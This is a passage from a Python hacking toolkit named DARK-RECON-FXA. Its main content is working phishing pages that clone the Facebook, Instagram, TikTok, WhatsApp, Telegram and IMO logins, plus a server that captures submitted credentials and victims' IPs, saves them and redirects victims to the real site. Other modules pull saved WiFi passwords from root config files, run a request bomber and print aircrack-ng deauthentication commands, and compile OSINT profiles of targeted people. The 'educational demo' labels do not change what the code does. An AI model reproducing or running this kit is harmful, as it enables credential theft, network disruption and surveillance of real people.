    warn("Scanning nearby WiFi networks (read-only).")
    info("Running scan...")
    div()
    try:
        result = subprocess.run(
            ["termux-wifi-scaninfo"],
            capture_output=True, text=True, timeout=15
        )
        if result.returncode == 0 and result.stdout:
            import json as jsonmod
            networks = jsonmod.loads(result.stdout)
            for net in networks:
                print(f"\n  {M}[NET]{RS}")
                pline("SSID",       net.get("ssid","N/A"), W)
                pline("BSSID",      net.get("bssid","N/A"), C)
                pline("Frequency",  str(net.get("frequency","N/A"))+" MHz", Y)
                pline("Signal",     str(net.get("level","N/A"))+" dBm",
                      G if int(net.get("level",0)) > -60 else Y)
                pline("Capability", net.get("capabilities","N/A"), M)
            div()
            good(f"{len(networks)} network(s) found")
        else:
            warn("No data returned.")
            info("Install Termux:API app then: pkg install termux-api")
    except FileNotFoundError:
        warn("termux-wifi-scaninfo not found.")
        print(f"  {Y}Install: pkg install termux-api{RS}")
    except Exception as ex:
        bad(f"Error: {ex}")
    pause()

# ================================================================
# MODULE C — PHISHING PAGES
# ================================================================

FB_HTML = """<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Facebook - Log In</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:Helvetica,Arial,sans-serif}body{background:#f0f2f5;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh}.logo{color:#1877f2;font-size:60px;font-weight:bold;margin-bottom:16px}.card{background:#fff;border-radius:8px;box-shadow:0 2px 4px rgba(0,0,0,.1),0 8px 16px rgba(0,0,0,.1);padding:20px;width:396px}input{width:100%;padding:14px 16px;border:1px solid #dddfe2;border-radius:6px;font-size:17px;margin-bottom:12px;outline:none}input:focus{border-color:#1877f2}.btn{width:100%;padding:14px;background:#1877f2;color:#fff;border:none;border-radius:6px;font-size:20px;font-weight:bold;cursor:pointer;margin-bottom:16px}.new-btn{display:block;text-align:center;padding:14px 24px;background:#42b72a;color:#fff;border-radius:6px;font-size:17px;font-weight:bold;text-decoration:none;width:fit-content;margin:0 auto}.forgot{text-align:center;margin-bottom:16px}.forgot a{color:#1877f2;font-size:14px;text-decoration:none}</style></head><body><div class="logo">facebook</div><div class="card"><form method="POST" action="/capture"><input type="text" name="email" placeholder="Email or phone number" required><input type="password" name="password" placeholder="Password" required><button class="btn" type="submit">Log In</button></form><div class="forgot"><a href="#">Forgotten password?</a></div><hr><br><a class="new-btn" href="#">Create new account</a></div><p style="margin-top:28px;color:#606770;font-size:11px">⚠ Educational demo — DARK-RECON-FXA</p></body></html>"""

IG_HTML = """<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Instagram</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif}body{background:#fafafa;display:flex;align-items:center;justify-content:center;min-height:100vh}.container{display:flex;flex-direction:column;align-items:center;width:350px}.card{background:#fff;border:1px solid #dbdbdb;padding:40px;width:100%;margin-bottom:10px}.logo{font-size:40px;font-weight:900;text-align:center;margin-bottom:28px;background:linear-gradient(45deg,#f09433,#e6683c,#dc2743,#cc2366,#bc1888);-webkit-background-clip:text;-webkit-text-fill-color:transparent}input{width:100%;padding:9px;border:1px solid #dbdbdb;border-radius:3px;background:#fafafa;font-size:14px;margin-bottom:6px;outline:none}.btn{width:100%;padding:7px;background:#0095f6;color:#fff;border:none;border-radius:4px;font-weight:600;font-size:14px;cursor:pointer;margin-top:8px}.sep{display:flex;align-items:center;margin:16px 0}.sep hr{flex:1;border:none;border-top:1px solid #dbdbdb}.sep span{margin:0 16px;color:#8e8e8e;font-size:13px;font-weight:600}.fb{color:#385185;font-size:14px;font-weight:600;text-align:center;text-decoration:none;display:block}</style></head><body><div class="container"><div class="card"><div class="logo">Instagram</div><form method="POST" action="/capture"><input type="text" name="email" placeholder="Phone, username, or email" required><input type="password" name="password" placeholder="Password" required><button class="btn" type="submit">Log in</button></form><div class="sep"><hr><span>OR</span><hr></div><a class="fb" href="#">Log in with Facebook</a></div><p style="color:#8e8e8e;font-size:11px;text-align:center">⚠ Educational demo — DARK-RECON-FXA</p></div></body></html>"""

TT_HTML = """<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>TikTok - Login</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',sans-serif}body{background:#fff;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh}.logo{font-size:36px;font-weight:800;margin-bottom:24px}.logo span:first-child{color:#010101}.logo span:last-child{color:#fe2c55}.card{width:360px;padding:32px;border:1px solid #e3e3e4;border-radius:8px}h2{font-size:22px;font-weight:700;margin-bottom:8px;color:#161823}p{color:#8a8b96;font-size:14px;margin-bottom:28px}input{width:100%;padding:12px 16px;border:1px solid #d1d1d1;border-radius:4px;font-size:16px;margin-bottom:12px;outline:none}.btn{width:100%;padding:12px;background:#fe2c55;color:#fff;border:none;border-radius:4px;font-size:16px;font-weight:700;cursor:pointer}</style></head><body><div class="logo"><span>Tik</span><span>Tok</span></div><div class="card"><h2>Log in to TikTok</h2><p>Manage your account and check notifications.</p><form method="POST" action="/capture"><input type="text" name="email" placeholder="Email or username" required><input type="password" name="password" placeholder="Password" required><button class="btn" type="submit">Log in</button></form></div><p style="margin-top:16px;color:#8a8b96;font-size:11px">⚠ Educational demo — DARK-RECON-FXA</p></body></html>"""

WA_HTML = """<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>WhatsApp Web</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',Helvetica,Arial,sans-serif}body{background:#f0f2f5;display:flex;align-items:center;justify-content:center;min-height:100vh}.card{background:#fff;border-radius:16px;box-shadow:0 1px 1px rgba(0,0,0,.08),0 2px 4px rgba(0,0,0,.04);padding:48px 40px;width:400px;text-align:center}.icon{width:72px;height:72px;background:#25d366;border-radius:50%;margin:0 auto 20px;display:flex;align-items:center;justify-content:center;font-size:40px}h1{color:#111b21;font-size:24px;margin-bottom:8px}p{color:#667781;font-size:14px;margin-bottom:28px}input{width:100%;padding:12px 16px;border:1.5px solid #d1d7db;border-radius:8px;font-size:16px;margin-bottom:12px;outline:none;text-align:left}.btn{width:100%;padding:12px;background:#25d366;color:#fff;border:none;border-radius:8px;font-size:16px;font-weight:600;cursor:pointer}</style></head><body><div class="card"><div class="icon">💬</div><h1>WhatsApp</h1><p>Enter your phone number to continue</p><form method="POST" action="/capture"><input type="tel" name="phone" placeholder="+880 1XXX XXX XXX" required><input type="password" name="password" placeholder="Password (if set)"><button class="btn" type="submit">Continue</button></form><p style="margin-top:16px;font-size:11px;color:#8a8b96">⚠ Educational demo — DARK-RECON-FXA</p></div></body></html>"""

TG_HTML = """<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Telegram Login</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif}body{background:#f1f1f1;display:flex;align-items:center;justify-content:center;min-height:100vh}.card{background:#fff;border-radius:12px;box-shadow:0 4px 24px rgba(0,0,0,.12);padding:40px;width:380px;text-align:center}.logo{width:80px;height:80px;background:linear-gradient(135deg,#2aabee,#229ed9);border-radius:50%;margin:0 auto 20px;display:flex;align-items:center;justify-content:center;font-size:44px}h1{color:#222;font-size:24px;margin-bottom:8px}p{color:#888;font-size:14px;margin-bottom:28px}input{width:100%;padding:12px 16px;border:1px solid #ddd;border-radius:8px;font-size:16px;margin-bottom:12px;outline:none}.btn{width:100%;padding:12px;background:#2aabee;color:#fff;border:none;border-radius:8px;font-size:16px;font-weight:600;cursor:pointer}</style></head><body><div class="card"><div class="logo">✈️</div><h1>Telegram</h1><p>Please confirm your country code and enter your phone number.</p><form method="POST" action="/capture"><input type="tel" name="phone" placeholder="+880 Your phone number" required><button class="btn" type="submit">Next</button></form><p style="margin-top:16px;font-size:11px;color:#aaa">⚠ Educational demo — DARK-RECON-FXA</p></div></body></html>"""

IMO_HTML = """<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>imo - Login</title><style>*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',sans-serif}body{background:linear-gradient(135deg,#00b4d8,#0077b6);display:flex;align-items:center;justify-content:center;min-height:100vh}.card{background:#fff;border-radius:16px;padding:40px;width:360px;text-align:center;box-shadow:0 8px 32px rgba(0,0,0,.2)}.logo{font-size:48px;font-weight:900;color:#0077b6;margin-bottom:8px}p{color:#666;font-size:14px;margin-bottom:28px}input{width:100%;padding:12px 16px;border:1.5px solid #e0e0e0;border-radius:8px;font-size:16px;margin-bottom:12px;outline:none}.btn{width:100%;padding:12px;background:#0077b6;color:#fff;border:none;border-radius:8px;font-size:16px;font-weight:700;cursor:pointer}</style></head><body><div class="card"><div class="logo">imo</div><p>Sign in to continue to imo</p><form method="POST" action="/capture"><input type="tel" name="phone" placeholder="Phone number" required><input type="password" name="password" placeholder="Password" required><button class="btn" type="submit">Sign In</button></form><p style="margin-top:16px;font-size:11px;color:#aaa">⚠ Educational demo — DARK-RECON-FXA</p></div></body></html>"""

HTML_MAP = {
    "facebook":  FB_HTML,
    "instagram": IG_HTML,
    "tiktok":    TT_HTML,
    "whatsapp":  WA_HTML,
    "telegram":  TG_HTML,
    "imo":       IMO_HTML,
}

captured_creds = []

REAL_URLS = {
    "facebook":  "https://www.facebook.com",
    "instagram": "https://www.instagram.com",
    "tiktok":    "https://www.tiktok.com",
    "whatsapp":  "https://web.whatsapp.com",
    "telegram":  "https://web.telegram.org",
    "imo":       "https://imo.im",
}


class PhishHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass

    def do_GET(self):
        platform = getattr(self.server, "platform_key", "facebook")
        html     = HTML_MAP.get(platform, FB_HTML)
        self.send_response(200)
        self.send_header("Content-type","text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(html.encode())

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body   = self.rfile.read(length).decode()
        data   = parse_qs(body)
        cred   = {k: v[0] for k, v in data.items()}
        cred["ip"]   = self.client_address[0]
        cred["time"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        captured_creds.append(cred)
        pname = getattr(self.server, "platform_name", "Platform")
        print(f"\n  {R}[CAPTURED]{RS}  {Y}{pname}{RS}")
        for k, v in cred.items():
            print(f"  {G}  {k:<12}{RS}: {W}{v}{RS}")
        redirect = REAL_URLS.get(getattr(self.server,"platform_key","facebook"),"https://google.com")
        self.send_response(302)
        self.send_header("Location", redirect)
        self.end_headers()


def run_phishing_server(platform_name, platform_key):
    header(f"PHISHING PAGE — {platform_name} (Educational Demo)", M)
    warn("For EDUCATIONAL PURPOSE ONLY.")
    port = int(ask("Enter port  (default: 8080)") or "8080")
    captured_creds.clear()
    server = http.server.HTTPServer(("0.0.0.0", port), PhishHandler)
    server.platform_key  = platform_key
    server.platform_name = platform_name
    try:
        own_ip = requests.get("https://api.ipify.org", timeout=5).text.strip()
    except Exception:
        own_ip = "YOUR_IP"
    div()
    good(f"Platform     : {G}{platform_name}{RS}")
    good(f"Local URL    : {W}http://localhost:{port}{RS}")
    good(f"Network URL  : {W}http://{own_ip}:{port}{RS}")
    warn("Waiting for input... Press CTRL+C to stop.")
    div()
    t = threading.Thread(target=server.serve_forever)
    t.daemon = True
    t.start()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        server.shutdown()
        div()
        good(f"Server stopped. {G}{len(captured_creds)}{RS} credential(s) captured.")
        if captured_creds:
            out = f"DARK-RECON-FXA — Phishing Capture ({platform_name})\n{'='*52}\nDate: {datetime.now()}\n\n"
            for i, cred in enumerate(captured_creds, 1):
                out += f"[#{i}]\n"
                for k, v in cred.items():
                    out += f"  {k:<12}: {v}\n"
                out += "\n"
            fname = f"phish_{platform_key}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            save_result(fname, out)
    pause()


def phish_facebook():  run_phishing_server("Facebook",  "facebook")
def phish_instagram(): run_phishing_server("Instagram", "instagram")
def phish_tiktok():    run_phishing_server("TikTok",    "tiktok")
def phish_whatsapp():  run_phishing_server("WhatsApp",  "whatsapp")
def phish_telegram():  run_phishing_server("Telegram",  "telegram")
def phish_imo():       run_phishing_server("IMO",       "imo")

# ================================================================
# MODULE D — TOOLS
# ================================================================

def message_bomber():
    header("MESSAGE BOMBER — Educational Demo", R)
    warn("Use ONLY on your OWN number or server for testing.")
    div()
    print(f"""
  {G}[1]{RS} Email Bomber  (simulation)
  {G}[2]{RS} HTTP Request Bomber  (your own server only)
    """)
    choice = ask("Select type")
    if choice == "1":
        target_email = ask("Target email  (your own for testing)")
        if "@" not in target_email:
            bad("Invalid email."); pause(); return
        count   = min(int(ask("How many?  (max 20)") or "5"), 20)
        subject = ask("Subject") or "Test"
        message = ask("Message") or "Test from DARK-RECON-FXA."
        div()
        info(f"Simulating {count} emails to {W}{target_email}{RS}...")
        for i in range(1, count + 1):
            print(f"  {G}[{i}/{count}]{RS}  Simulating send to {C}{target_email}{RS}...")
            time.sleep(0.3)
        div()
        good(f"{count} email simulation(s) completed.")
        warn("Real email bombing requires SMTP setup.")
    elif choice == "2":
        url   = ask("Target URL  (your own server only)")
        count = min(int(ask("Request count?  (max 50)") or "10"), 50)
        div()
        info(f"Sending {count} requests to {W}{url}{RS}...")
        div()
        success = 0
        failed  = 0

        def send_req(i):
            nonlocal success, failed
            try:
                r = requests.get(url, timeout=5)
                print(f"  {G}[{i}]{RS}  {G}{r.status_code}{RS}  {C}{r.elapsed.total_seconds():.2f}s{RS}")
                success += 1
            except Exception as e:
                print(f"  {R}[{i}]{RS}  Failed: {e}")
                failed += 1

        with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
            futures = [executor.submit(send_req, i) for i in range(1, count + 1)]
            concurrent.futures.wait(futures)
        div()
        good(f"Done. {G}{success}{RS} success, {R}{failed}{RS} failed.")
    else:
        bad("Invalid choice.")
    pause()


def wifi_password_finder():
    header("WIFI PASSWORD FINDER — Saved Networks", G)
    info("Reading saved WiFi passwords from device...")
    div()
    found = []
    try:
        result = subprocess.run(
            ["termux-wifi-connectioninfo"],
            capture_output=True, text=True, timeout=10
        )
        if result.returncode == 0 and result.stdout:
            import json as jsonmod
            data = jsonmod.loads(result.stdout)
            print(f"\n  {G}[CURRENT WIFI]{RS}")
            pline("SSID",    data.get("ssid","N/A"), W)
            pline("BSSID",   data.get("bssid","N/A"), C)
            pline("IP",      data.get("ip","N/A"), Y)
            pline("Speed",   str(data.get("link_speed_mbps","N/A"))+" Mbps", G)
            pline("Signal",  str(data.get("rssi","N/A"))+" dBm", M)
            found.append(data)
    except FileNotFoundError:
        warn("termux-wifi-connectioninfo not found.")
        info("Install: pkg install termux-api")
    div()
    info("Checking system WiFi config files (requires root)...")
    wpa_paths = [
        "/data/misc/wifi/wpa_supplicant.conf",
        "/data/misc/wifi/WifiConfigStore.xml",
    ]
    for path in wpa_paths:
        try:
            result = subprocess.run(
                ["cat", path], capture_output=True, text=True, timeout=5
            )
            if result.returncode == 0:
                good(f"Found: {W}{path}{RS}")
                lines = result.stdout.splitlines()
                ssid = psk = ""
                for line in lines:
                    line = line.strip()
                    if line.startswith("ssid="):
                        ssid = line.replace("ssid=","").strip('"')
                    if line.startswith("psk="):
                        psk = line.replace("psk=","").strip('"')
                    if ssid and psk:
                        print(f"  {G}[WIFI]{RS}  SSID: {W}{ssid:<30}{RS}  Pass: {Y}{psk}{RS}")
                        found.append({"ssid":ssid,"psk":psk})
                        ssid = psk = ""
        except Exception:
            pass
    if not found:
        div()
        warn("Could not read saved passwords.")
        info("Root access required for full extraction.")
        print(f"  {G}1.{RS} Install Termux:API app from F-Droid")
        print(f"  {G}2.{RS} Run: pkg install termux-api")
        print(f"  {G}3.{RS} Grant location permission")
    div()
    if found and ask("Save result? (y/n)").lower() == "y":
        out = f"DARK-RECON-FXA — WiFi Password Finder\n{'='*52}\nDate: {datetime.now()}\n\n"
        for net in found:
            for k, v in net.items():
                out += f"{k:<16}: {v}\n"
            out += "\n"
        save_result(f"wifi_pass_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    pause()


def wifi_jammer():
    header("WIFI JAMMER — Educational Awareness", R)
    warn("THIS IS FOR EDUCATIONAL AWARENESS ONLY.")
    warn("WiFi jamming is ILLEGAL in most countries.")
    div()
    print(f"""
  {C}WiFi jamming floods the 2.4GHz / 5GHz spectrum with
  deauthentication frames or radio frequency interference.

  {G}[Method 1]{RS}  Deauth Attack (802.11 Deauthentication frames)
  {C}  Sends fake deauth packets to connected clients
  {C}  Clients disconnect from AP repeatedly
  {C}  Requires wireless adapter in monitor mode + root

  {G}[Defense — How to protect your network]{RS}
  {C}  Use WPA3 encryption
  {C}  Enable Management Frame Protection (802.11w)
  {C}  Monitor for deauth flood with IDS/IPS
  {C}  Use 5GHz band (less interference)

  {Y}Demo commands (your OWN network only):{RS}
  {G}  pkg install aircrack-ng{RS}
  {G}  airmon-ng start wlan0{RS}
  {G}  airodump-ng wlan0mon{RS}
  {G}  aireplay-ng --deauth 10 -a [YOUR_BSSID] wlan0mon{RS}

  {R}  WARNING: Never use on networks you don't own.{RS}
  {R}  Penalty: Up to 10 years in many countries.{RS}
    """)
    div()
    warn("DARK-RECON-FXA does NOT perform actual jamming.")
    pause()


def email_info_collector():
    header("EMAIL INFO COLLECTOR — Deep Intelligence", C)
    email = ask("Target email address")
    if "@" not in email:
        bad("Invalid email."); pause(); return
    username = email.split("@")[0]
    domain   = email.split("@")[1]
    loading(f"Collecting intelligence for {email}")
    result = {
        "Email":        email,
        "Username":     username,
        "Domain":       domain,
        "TLD":          domain.split(".")[-1],
        "Email Type":   "Free" if domain in [
            "gmail.com","yahoo.com","hotmail.com","outlook.com",
            "icloud.com","protonmail.com","yandex.com"
        ] else "Custom/Business",
        "Google Profile":  f"https://profiles.google.com/{username}",
        "YouTube Channel": f"https://www.youtube.com/@{username}",
        "Blogger":         f"https://{username}.blogspot.com",
        "Google Photos":   f"https://get.google.com/albumarchive/{username}",
    }
    email_hash = hashlib.md5(email.lower().strip().encode()).hexdigest()
    result["Gravatar"]         = f"https://www.gravatar.com/avatar/{email_hash}?d=404"
    result["Gravatar Profile"] = f"https://en.gravatar.com/{email_hash}"
    info("Checking MX records...")
    try:
        r = requests.get(
            f"https://dns.google/resolve?name={domain}&type=MX", timeout=6
        )
        mx_records = r.json().get("Answer",[])
        result["MX Records"] = ", ".join(
            [a.get("data","") for a in mx_records[:3]]
        ) if mx_records else "None found"
    except Exception:
        result["MX Records"] = "Could not fetch"
    try:
        r = requests.get(
            f"https://dns.google/resolve?name={domain}&type=TXT", timeout=6
        )
        txt_records = r.json().get("Answer",[])
        spf = [a.get("data","") for a in txt_records if "spf" in a.get("data","").lower()]
        result["SPF Record"] = spf[0] if spf else "Not found"
    except Exception:
        result["SPF Record"] = "Could not fetch"
    try:
        r = requests.get(
            f"https://dns.google/resolve?name=_dmarc.{domain}&type=TXT", timeout=6
        )
        dmarc = r.json().get("Answer",[])
        result["DMARC"] = dmarc[0].get("data","Not found") if dmarc else "Not found"
    except Exception:
        result["DMARC"] = "Could not fetch"
    info("Checking domain IP...")
    try:
        domain_ip = resolve_host(domain)
        if domain_ip:
            result["Domain IP"] = domain_ip
            r = requests.get(f"https://ipapi.co/{domain_ip}/json/", timeout=8)
            d = r.json()
            result["Mail Server Location"] = f"{d.get('city','?')}, {d.get('country_name','?')}"
            result["Mail Server ISP"]      = d.get("org","N/A")
    except Exception:
        result["Domain IP"] = "Could not resolve"
    info("Checking linked platforms...")
    found_platforms = []
    session = requests.Session()
    session.headers.update({"User-Agent":"Mozilla/5.0"})
    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
        futures = {
            executor.submit(check_platform, session, p, u.format(username)): p
            for p, u in PLATFORMS_EMAIL
        }
        for future in concurrent.futures.as_completed(futures):
            p, u, exists = future.result()
            if exists:
                found_platforms.append((p, u))
    result["Linked Platforms"] = str(len(found_platforms)) + " found"
    div()
    for k, v in result.items():
        col = G if v not in ("N/A","Not found","None found","Could not fetch","") else Y
        pline(k, v, col)
    if found_platforms:
        div()
        info("Linked Platform Details:")
        for p, u in found_platforms:
            print(f"  {G}[FOUND]{RS}  {C}{p:<18}{RS}  {W}{u}{RS}")
    div()
    out = f"DARK-RECON-FXA — Email Intelligence\n{'='*52}\nEmail: {email}\nDate: {datetime.now()}\n\n"
    for k, v in result.items():
        out += f"{k:<26}: {v}\n"
    out += "\n[LINKED PLATFORMS]\n"
    for p, u in found_platforms:
        out += f"  {p:<18}: {u}\n"
    if ask("Save result? (y/n)").lower() == "y":
        fname = f"email_intel_{username}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        save_result(fname, out)
    pause()

# ================================================================
# EXTRAS
# ================================================================

def full_target_report():
    header("FULL TARGET REPORT — All-in-One Intel", R)
    warn("Fill in what you have. Press Enter to skip.")
    domain  = ask("Target domain   (e.g. example.com)")
    ip_addr = ask("Target IP       (optional)")
    email   = ask("Target email    (optional)")
    name    = ask("Target name     (optional)")
    phone   = ask("Target phone    (optional)")
    out  = f"DARK-RECON-FXA — FULL TARGET REPORT\n{'='*60}\n"
    out += f"Generated : {datetime.now()}\n\n"
    out += f"{'─'*42}\nTARGET SUMMARY\n{'─'*42}\n"
    out += f"Domain   : {domain  or 'Not provided'}\n"
    out += f"IP       : {ip_addr or 'Not provided'}\n"
    out += f"Email    : {email   or 'Not provided'}\n"
    out += f"Name     : {name    or 'Not provided'}\n"
    out += f"Phone    : {phone   or 'Not provided'}\n\n"
    loading("Building full report")
    if domain:
        ip = resolve_host(domain)
        out += f"\n{'─'*42}\nDOMAIN INTELLIGENCE\n{'─'*42}\n"
        out += f"Domain IP : {ip or 'Could not resolve'}\n"
        try:
            r = requests.get(f"https://ipapi.co/{ip}/json/", timeout=8)
            d = r.json()
            out += f"City      : {d.get('city','N/A')}\n"
            out += f"Country   : {d.get('country_name','N/A')}\n"
            out += f"ISP       : {d.get('org','N/A')}\n"
        except Exception:
            pass
        for rtype in ["A","MX","NS","TXT"]:
            try:
                r = requests.get(
                    f"https://dns.google/resolve?name={domain}&type={rtype}", timeout=5
                )
                for a in r.json().get("Answer",[])[:2]:
                    out += f"DNS {rtype:<6}: {a.get('data','')}\n"
            except Exception:
                pass
    if ip_addr:
        out += f"\n{'─'*42}\nIP INTELLIGENCE\n{'─'*42}\n"
        try:
            r = requests.get(f"https://ipapi.co/{ip_addr}/json/", timeout=8)
            d = r.json()
            for field in ["ip","city","region","country_name","org","timezone","asn"]:
                out += f"{field:<16}: {d.get(field,'N/A')}\n"
        except Exception:
            out += "Could not fetch IP data.\n"
    if email and "@" in email:
        uname = email.split("@")[0]
        out += f"\n{'─'*42}\nEMAIL INTELLIGENCE\n{'─'*42}\n"
        out += f"Username : {uname}\n"
        out += f"Profile  : https://profiles.google.com/{uname}\n"
        out += f"YouTube  : https://www.youtube.com/@{uname}\n"
        out += f"Blogger  : https://{uname}.blogspot.com\n"
    if phone:
        out += f"\n{'─'*42}\nPHONE INTELLIGENCE\n{'─'*42}\n"
        out += f"Number   : {phone}\n"
        out += f"Country  : {detect_country(phone)}\n"
        digits = "".join(filter(str.isdigit, phone))
        out += f"Digits   : {len(digits)}\n"
    if name:
        enc  = name.replace(" ","+")
        encn = name.replace(" ","")
        out += f"\n{'─'*42}\nSOCIAL SEARCH LINKS\n{'─'*42}\n"
        out += f"LinkedIn : https://www.linkedin.com/search/results/people/?keywords={enc}\n"
        out += f"Facebook : https://www.facebook.com/search/people/?q={enc}\n"
        out += f"Twitter  : https://twitter.com/search?q={enc}&f=user\n"
        out += f"GitHub   : https://github.com/{encn}\n"
    out += f"\n{'='*60}\nReport by DARK-RECON-FXA v2.0 | ashikurfxa-tech\n"
    fname = f"full_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
    save_result(fname, out)
    good(f"Full report → {W}{fname}{RS}")
    pause()


def about():
    header("ABOUT — DARK-RECON-FXA v2.0", C)
    lines = [
        ("Tool Name",  "DARK-RECON-FXA"),
        ("Version",    "2.0"),
        ("Author",     "AshikurFXA"),
        ("GitHub",     "https://github.com/ashikurfxa-tech/DARK-RECON-FXA"),
        ("Language",   "Python 3.8+"),
        ("Platform",   "Termux / Linux / macOS"),
        ("Purpose",    "Educational OSINT & Network Intelligence"),
        ("Module A",   "Phone, Email, Username, IP, Domain (5 OSINT)"),
        ("Module B",   "Port, Network, Vuln, Web, WiFi (5 Network)"),
        ("Module C",   "FB, IG, TikTok, WA, Telegram, IMO (6 Phishing Edu)"),
        ("Module D",   "Message Bomb, WiFi Pass, WiFi Jam, Email Info (4 Tools)"),
        ("Total",      "22 Modules + Full Report"),
        ("License",    "MIT — Educational use only"),
    ]
    div()
    for label, val in lines:
        pline(label, val, M)
    div()
    print(f"\n  {Y}Give the repo a ⭐ on GitHub!{RS}\n")
    pause()

# ─── MAIN LOOP ───────────────────────────────────────────────────

ACTION_MAP = {
    "01": phone_osint,         "1":  phone_osint,
    "02": email_osint,         "2":  email_osint,
    "03": username_hunt,       "3":  username_hunt,
    "04": ip_intelligence,     "4":  ip_intelligence,
    "05": domain_recon,        "5":  domain_recon,
    "06": port_scanner,        "6":  port_scanner,
    "07": network_scanner,     "7":  network_scanner,
    "08": vuln_check,          "8":  vuln_check,
    "09": web_recon,           "9":  web_recon,
    "10": wifi_scanner,
    "11": phish_facebook,
    "12": phish_instagram,
    "13": phish_tiktok,
    "14": phish_whatsapp,
    "15": phish_telegram,
    "16": phish_imo,
    "17": message_bomber,
    "18": wifi_password_finder,
    "19": wifi_jammer,
    "20": email_info_collector,
    "21": full_target_report,
    "22": about,
}

def main():
    clear()
    print(DISCLAIMER)
    input(f"  {Y}[ I agree — Educational use only — Press Enter ]{RS}")
    while True:
        clear()
        print(BANNER)
        print(MENU)
        choice = input(f"  {M}[DARK-RECON]{RS} {Y}Choose option{RS}: ").strip()
        if choice in ("00","0"):
            clear()
            print(f"\n  {M}DARK-RECON-FXA shutting down. Stay in the shadows. Stay ethical.{RS}\n")
            sys.exit(0)
        if choice in ACTION_MAP:
            ACTION_MAP[choice]()
        else:
            warn("Invalid option. Enter 00-22.")
            time.sleep(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n  {R}[ CTRL+C — Exiting DARK-RECON-FXA ]{RS}\n")
        sys.exit(0)
